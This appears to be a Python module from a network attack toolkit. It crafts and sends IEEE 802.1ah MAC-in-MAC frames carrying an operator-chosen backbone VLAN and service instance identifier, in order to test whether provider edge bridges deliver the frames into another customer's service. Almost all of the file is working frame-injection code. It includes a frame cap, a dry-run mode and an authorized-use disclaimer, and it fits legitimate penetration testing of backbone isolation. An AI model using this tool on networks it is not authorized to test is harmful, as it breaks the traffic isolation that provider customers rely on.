"""PBB encapsulation abuse: send 802.1ah (MAC-in-MAC) frames with a chosen backbone and service instance.

Provider Backbone Bridges (IEEE 802.1ah) carry customer frames across a backbone. The edge encapsulates
each customer frame with a backbone header (B-DA, B-SA and a B-TAG with a backbone VLAN ID), and an
I-TAG that carries a 24-bit service instance identifier (I-SID). The I-SID selects the customer
service the frame belongs to. The core bridges switch on the backbone MAC and VLAN, and the edge maps
the I-SID to the service. A frame that claims an I-SID the sender does not own can be delivered into
another customer's service instance if the edge does not check it.

This module sends PBB frames from the operator's port with a backbone VLAN ID, a service instance
identifier (I-SID), the I-TAG flags and the customer addresses that the operator chooses. The frames
carry no key and no integrity value: PBB itself has none. The module does not check whether any edge
accepts or maps the I-SID. The effect is seen on the far side: whether the frame reaches the service
instance the I-SID names, and whether it reaches a port outside that service.

Frame layout, with a B-TAG: B-DA (6), B-SA (6), B-TAG EtherType 0x88A8 (2), B-TCI (2: PCP 3 bits,
DEI 1 bit, VID 12 bits), I-TAG EtherType 0x88E7 (2), I-TAG flags (1: I-PCP 3 bits, I-DEI 1 bit, UCA 1
bit, 3 reserved bits), I-SID (3), C-DA (6), C-SA (6), payload.

Verified from sources: the B-TAG EtherType 0x88A8 and the B-TCI with PCP, DEI and a 12-bit VID; the I-TAG
EtherType 0x88E7; the I-SID as a 24-bit field; the I-TAG carries PCP, DEI and the customer address
indicator. Not verified against the standard text: the bit positions of the I-TAG flags byte (the module
puts I-PCP in the top 3 bits, I-DEI next and UCA next, consistent with the B-TCI order). One source lists
MIM EtherType 0x887E in a field list and 0x88E7 elsewhere; the module uses 0x88E7.

Intended only for networks you own or are explicitly authorized to test.
"""

from __future__ import annotations

import threading
from collections.abc import Callable
from dataclasses import dataclass, replace
from typing import Any

from scapy.all import Ether, sendp
from scapy.packet import Packet, Raw

from macabre.attacks.common import Runner, normalize_unicast_mac, read_interface_mac, run_command

ETHERTYPE_B_TAG = 0x88A8
ETHERTYPE_I_TAG = 0x88E7
MAX_VID = 0x0FFF
MAX_ISID = 0xFFFFFF
MAX_COUNT = 20
MAX_INTERVAL_SECONDS = 10.0
MAX_PAYLOAD = 1400
DEFAULT_PAYLOAD = b"MACabre PBB probe"


@dataclass(frozen=True)
class PbbConfig:
    iface: str                          # operator interface, on the backbone-facing segment under test
    b_vid: int = 100                    # backbone VLAN ID, 0 to 4095
    i_sid: int = 1000                   # service instance identifier, 0 to 2^24 - 1
    i_pcp: int = 0                      # I-TAG priority, 0 to 7
    i_dei: bool = False                 # I-TAG drop eligible bit
    uca: bool = False                   # I-TAG use customer address bit
    b_destination: str = "ff:ff:ff:ff:ff:ff"  # backbone destination MAC
    c_destination: str = "ff:ff:ff:ff:ff:ff"  # customer destination MAC
    source_mac: str = ""                # backbone source MAC and customer source MAC; empty = this interface's MAC
    payload: bytes = DEFAULT_PAYLOAD
    count: int = 3                      # frames to send, 1 to 20
    interval: float = 1.0               # seconds between frames
    dry_run: bool = False               # build frames but do not send them

    def __post_init__(self) -> None:
        if not 0 <= self.b_vid <= MAX_VID:
            raise ValueError("The backbone VLAN ID must be between 0 and 4095.")
        if not 0 <= self.i_sid <= MAX_ISID:
            raise ValueError("The I-SID must be between 0 and 16777215.")
        if not 0 <= self.i_pcp <= 7:
            raise ValueError("The I-TAG priority must be between 0 and 7.")
        if self.source_mac:
            normalize_unicast_mac(self.source_mac)
        if not 1 <= len(self.payload) <= MAX_PAYLOAD:
            raise ValueError(f"The payload must be between 1 and {MAX_PAYLOAD} octets.")
        if not 1 <= self.count <= MAX_COUNT:
            raise ValueError(f"The count must be between 1 and {MAX_COUNT}.")
        if not 0 < self.interval <= MAX_INTERVAL_SECONDS:
            raise ValueError(f"The interval must be between 0 and {MAX_INTERVAL_SECONDS:g} seconds.")


@dataclass
class PbbStats:
    frames: int = 0
    source_mac: str = ""
    status: str = ""


def build_i_tag_flags(i_pcp: int, i_dei: bool, uca: bool) -> int:
    """I-TAG flags byte: I-PCP (3 bits), I-DEI (1), UCA (1), 3 reserved bits clear."""
    return (i_pcp << 5) | (0x10 if i_dei else 0) | (0x08 if uca else 0)


def _any_mac_bytes(mac: str) -> bytes:
    """Six octets for any MAC, including broadcast and multicast: a customer destination may be either."""
    parts = mac.split(":")
    if len(parts) != 6:
        raise ValueError("A MAC address must have six octets.")
    try:
        return bytes(int(part, 16) for part in parts)
    except ValueError as exc:
        raise ValueError("A MAC address must be hexadecimal.") from exc


def build_b_tci(b_pcp: int, b_vid: int) -> bytes:
    """B-TCI: PCP (3 bits), DEI (1 bit, clear), VID (12 bits)."""
    return ((b_pcp << 13) | b_vid).to_bytes(2, "big")


def build_pbb_frame(
    b_source: str,
    b_destination: str,
    b_vid: int,
    i_sid: int,
    i_pcp: int,
    i_dei: bool,
    uca: bool,
    c_source: str,
    c_destination: str,
    payload: bytes,
) -> Packet:
    """Ethernet frame with a B-TAG, an I-TAG carrying the I-SID, and the customer addresses and payload."""
    i_tag = (
        ETHERTYPE_I_TAG.to_bytes(2, "big")
        + bytes([build_i_tag_flags(i_pcp, i_dei, uca)])
        + i_sid.to_bytes(3, "big")
    )
    customer = _any_mac_bytes(c_destination) + _any_mac_bytes(c_source) + payload
    b_tag = ETHERTYPE_B_TAG.to_bytes(2, "big") + build_b_tci(0, b_vid)
    return (
        Ether(src=normalize_unicast_mac(b_source), dst=b_destination, type=ETHERTYPE_B_TAG)
        / Raw(load=b_tag[2:] + i_tag + customer)
    )


def run_pbb_encapsulation(
    config: PbbConfig,
    stop_event: threading.Event,
    on_progress: Callable[[PbbStats], None],
    run: Runner | None = None,
    send: Callable[..., Any] | None = None,
) -> PbbStats:
    """Send `count` PBB frames with the configured backbone VLAN and I-SID, unless `stop_event` is set."""
    run = run or run_command
    send = send or sendp
    mac = normalize_unicast_mac(config.source_mac) if config.source_mac else read_interface_mac(config.iface, run)
    summary = f"B-VID {config.b_vid}, I-SID {config.i_sid}"

    if config.dry_run:
        stats = PbbStats(
            source_mac=mac,
            status=f"Dry run: would send {config.count} PBB frame(s) with {summary}. Nothing sent.",
        )
        on_progress(replace(stats))
        return stats

    stats = PbbStats(source_mac=mac)
    while not stop_event.is_set() and stats.frames < config.count:
        send(
            build_pbb_frame(mac, config.b_destination, config.b_vid, config.i_sid, config.i_pcp,
                            config.i_dei, config.uca, mac, config.c_destination, config.payload),
            iface=config.iface,
            verbose=False,
        )
        stats.frames += 1
        on_progress(replace(stats))
        stop_event.wait(config.interval)
    stats.status = (
        f"Sent {stats.frames} PBB frame(s) with {summary}. Check on the far side whether the frame reached the "
        "service instance the I-SID names, and whether it reached a port outside that service."
    )
    on_progress(replace(stats))
    return stats
